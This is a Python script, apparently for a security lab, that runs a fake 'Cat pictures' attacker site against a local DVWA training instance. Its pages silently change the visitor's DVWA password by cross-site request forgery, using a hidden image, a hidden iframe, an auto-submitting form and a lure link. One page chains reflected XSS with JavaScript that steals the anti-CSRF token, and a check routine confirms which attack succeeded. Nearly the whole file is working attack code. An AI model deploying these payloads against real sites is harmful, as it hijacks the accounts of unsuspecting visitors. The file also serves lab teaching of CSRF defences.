# A website that belongs to the attacker. Every page changes the DVWA password of whoever visits it, each in its own way.
# 1. Sign in at http://dvwa.localhost:5480 and choose a level.   2. python3 csrf.py   3. Open http://evil.localhost:5490
# The new password is the name of the page, so "python3 csrf.py check" can tell which one worked.
# Browsers send every *.localhost name to this computer, and they treat dvwa.localhost and evil.localhost as two sites.
import sys
from html import escape
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from dvwa import Session

DVWA = "http://dvwa.localhost:5480/vulnerabilities"


def change(word):
    return f"{DVWA}/csrf/?password_new={word}&password_conf={word}&Change=Change"


# High level: a script in DVWA's own page may read the token. This one arrives through the reflected XSS page.
STEAL = ("fetch('/vulnerabilities/csrf/').then(r=>r.text()).then(t=>{const k=t.match(/user_token' value='(\\w+)/)[1];"
         "fetch('/vulnerabilities/csrf/?password_new=token&password_conf=token&Change=Change&user_token='+k)"
         ".then(r=>r.text()).then(t=>{document.body.textContent=t.match(/Password Changed|incorrect/)})})")

PAGES = {
    "/image": f'<img src="{escape(change("image"))}" hidden>',
    "/frame": f'<iframe src="{escape(change("frame"))}" hidden></iframe>',
    "/form": f'<form method="post" action="{escape(change("form"))}"></form><script>document.forms[0].submit()</script>',
    "/link": f'<a href="{escape(change("link"))}">Show me the pictures</a>',
    "/token": f'<script>location = "{DVWA}/xss_r/?name=<img src=x onerror=eval(decodeURI(location.hash.slice(1)))>#" + {STEAL!r}</script>',
}


class Evil(BaseHTTPRequestHandler):
    def do_GET(self):
        links = "".join(f'<li><a href="{page}">{page}</a></li>' for page in PAGES)
        body = PAGES.get(self.path, f"<ul>{links}</ul>" if self.path == "/" else None)
        self.send_response(200 if body else 404)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(f"<!DOCTYPE html><title>Cat pictures</title><h1>Cat pictures</h1>{body or ''}".encode())


def check():
    for word in [page[1:] for page in PAGES]:
        try:
            Session("low", password=word)
            return f'the admin password is now "{word}"'
        except SystemExit:
            pass
    return "none of my pages worked"


if __name__ == "__main__":
    if "check" in sys.argv:
        sys.exit(print(check()))
    print("The attacker's website is on http://evil.localhost:5490")
    ThreadingHTTPServer(("127.0.0.1", 5490), Evil).serve_forever()
